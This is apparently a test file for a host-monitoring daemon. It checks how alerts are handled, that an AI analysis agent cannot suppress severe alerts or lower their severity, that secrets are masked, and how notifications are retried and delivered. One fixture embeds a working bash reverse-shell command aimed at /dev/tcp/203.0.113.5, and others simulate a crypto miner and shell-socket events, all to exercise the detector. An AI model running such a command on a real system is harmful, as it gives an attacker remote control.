import assert from 'node:assert/strict';
import { test } from 'node:test';
import { parseConfig } from '../src/config.ts';
import { Daemon } from '../src/daemon.ts';
import type { Message } from '../src/format.ts';
import { Dispatcher } from '../src/notify/dispatcher.ts';
import { Store } from '../src/store.ts';
import type { Analysis, HostEvent } from '../src/types.ts';

const tick = () => new Promise((r) => setTimeout(r, 20));
const off = { enabled: false };
const channel = { type: 'webhook', url: 'https://example.invalid/' };
const benign: Analysis = { verdict: 'benign', confidence: 1, severity: 'info', summary: 'fine', attackChain: '', actions: [] };

function setup(agent: Analysis | Error | undefined) {
  const sent: Message[] = [];
  const store = new Store(':memory:');
  const cfg = parseConfig({
    lang: 'en', host: 'h', channels: [channel], rules: { dir: '/nonexistent' },
    collectors: { journal: off, process: off, network: off, files: off },
    ...(agent ? { agent: { backend: 'claude', path: '/x' } } : {}),
  });
  const daemon = new Daemon(cfg, '/nonexistent', store, {
    send: async (_c, m) => void sent.push(m),
    analyse: async () => {
      if (agent instanceof Error) throw agent;
      return { analysis: agent!, costUsd: 0 };
    },
  });
  const status = () => store.recentAlerts(10).map((a) => `${a.alert.ruleId}:${a.status}`);
  return { sent, store, daemon, status };
}

const critical = (): HostEvent => ({ ts: Date.now(), type: 'process.shell_socket', fields: { pid: 1, remote: '203.0.113.5:4444' } });
const medium = (): HostEvent => ({ ts: Date.now(), type: 'net.listen', fields: { port: 9001, uid: 0 } });

test('the Agent cannot hold back or silence a severe alert', async () => {
  const { sent, daemon, status } = setup(benign);
  daemon.handle(critical());
  await tick();
  assert.deepEqual(status(), ['shell-on-socket:notified']);
  assert.equal(sent.length, 2, 'the alert, then the analysis');
  assert.match(sent[0]!.title, /CRITICAL/);
  assert.match(sent[1]!.title, /Agent analysis/);
});

test('a medium alert is archived only when the Agent is confident, and the digest still lists it', async () => {
  const sure = setup(benign);
  sure.daemon.handle(medium());
  await tick();
  assert.deepEqual(sure.status(), ['new-listening-port:archived']);
  assert.equal(sure.sent.length, 0);
  assert.match(sure.daemon.digest().text, /Archived by the Agent[\s\S]*New listening port/);

  const unsure = setup({ ...benign, confidence: 0.5 });
  unsure.daemon.handle(medium());
  await tick();
  assert.equal(unsure.sent.length, 1);
});

test('the Agent can raise the severity but not lower it', async () => {
  const up = setup({ ...benign, verdict: 'malicious', severity: 'critical' });
  up.daemon.handle(medium());
  await tick();
  assert.match(up.sent[0]!.title, /CRITICAL/);
  const down = setup({ ...benign, verdict: 'suspicious', severity: 'info' });
  down.daemon.handle(medium());
  await tick();
  assert.match(down.sent[0]!.title, /MEDIUM/);
});

test('the last Agent run is noted for the web page', async () => {
  const { daemon, store } = setup(new Error('Not logged in'));
  daemon.handle(critical());
  await tick();
  assert.equal((JSON.parse(store.getKv('agent')!) as { error: string }).error, 'Not logged in');
  const fine = setup(benign);
  fine.daemon.handle(critical());
  await tick();
  assert.equal((JSON.parse(fine.store.getKv('agent')!) as { error: null }).error, null);
});

test('alerts go out when the Agent fails or is off', async () => {
  const broken = setup(new Error('no network'));
  broken.daemon.handle(medium());
  await tick();
  assert.match(broken.sent[0]!.text, /Agent analysis unavailable: no network/);
  const none = setup(undefined);
  none.daemon.handle(medium());
  await tick();
  assert.equal(none.sent.length, 1);
});

test('one event gives one message, which shows the part of a long command that matched', async () => {
  const { sent, daemon, status } = setup(undefined);
  const cmdline = `sh -c ${'true; '.repeat(200)} app --password Hunter2x; bash -i >& /dev/tcp/203.0.113.5/443 0>&1; ${'true; '.repeat(200)}`;
  daemon.handle({ ts: Date.now(), type: 'process.start', fields: { pid: 5, comm: 'sh', uid: 0, exe: '/dev/shm/sh', cmdline } });
  await tick();
  assert.equal(sent.length, 1);
  assert.match(sent[0]!.text, /Matched: cmdline: .*\/dev\/tcp\/203\.0\.113\.5/);
  assert.match(sent[0]!.text, /Also matched: exec-hidden-temp/);
  assert.ok(!sent[0]!.text.includes('Hunter2x'));
  assert.deepEqual(status().sort(), ['exec-hidden-temp:recorded', 'reverse-shell-command:notified']);
});

test('secrets are masked before anything is stored or sent', async () => {
  const { sent, store, daemon } = setup(undefined);
  daemon.handle({ ts: Date.now(), type: 'process.start', fields: { pid: 5, comm: 'xmrig', uid: 0, cmdline: 'xmrig --password Hunter2x' } });
  await tick();
  assert.equal(sent.length, 1);
  assert.ok(!JSON.stringify([sent, store.recentAlerts(5)]).includes('Hunter2x'));
});

test('failed deliveries are retried; a flood is summarised and leaves room for critical alerts', async () => {
  const store = new Store(':memory:');
  let down = true;
  const sent: string[] = [];
  const d = new Dispatcher([{ type: 'webhook', url: 'https://x' }], store, (n) => ({ severity: 'high', title: `limited ${n}`, text: '' }), async (_c, m) => {
    if (down) throw new Error('offline');
    sent.push(m.title);
  });
  const now = Date.now();
  assert.equal(d.notify({ severity: 'high', title: 'first', text: '' }, now), true);
  await tick();
  assert.equal(store.outboxSize(), 1);
  down = false;
  await d.tick(now + 6000);
  assert.deepEqual(sent, ['first']);
  assert.equal(store.outboxSize(), 0);

  const accepted = Array.from({ length: 40 }, () => d.notify({ severity: 'medium', title: 'noise', text: '' }, now)).filter(Boolean).length;
  assert.equal(accepted, 14);
  assert.equal(d.notify({ severity: 'critical', title: 'real', text: '' }, now), true);
  await tick();
  await d.tick(now + 11 * 60_000);
  assert.ok(sent.includes('real') && sent.includes('limited 26'));
});

test('a hanging channel does not delay the others, and severe messages go first', async () => {
  const store = new Store(':memory:');
  const sent: string[] = [];
  let release = () => {};
  const d = new Dispatcher([{ type: 'webhook', url: 'https://a' }, { type: 'slack', url: 'https://b' }], store, () => ({ severity: 'high', title: '', text: '' }), async (c, m) => {
    if (c.type === 'slack') await new Promise<void>((r) => (release = r));
    sent.push(`${c.type}:${m.title}`);
  });
  for (const [title, severity] of [['1', 'medium'], ['2', 'medium'], ['3', 'critical']] as const) d.notify({ severity, title, text: '' });
  await tick();
  assert.deepEqual(sent, ['webhook:1', 'webhook:3', 'webhook:2']);
  for (let i = 0; i < 3; i++) {
    release();
    await tick();
  }
  assert.deepEqual(sent.slice(3), ['slack:1', 'slack:3', 'slack:2']);
});

test('alerts waiting for the Agent at shutdown are sent after a restart', async () => {
  const { sent, store, daemon } = setup(undefined);
  const a = { id: 'p1', ts: Date.now(), ruleId: 'new-listening-port', severity: 'medium' as const, title: { en: 'New listening port', zh: 'x' }, event: medium(), count: 1, suppressed: 0 };
  store.addAlert(a, 'pending');
  daemon.start();
  await tick();
  await daemon.stop();
  assert.equal(sent.length, 1);
  assert.equal(store.pendingAlerts().length, 0);
});
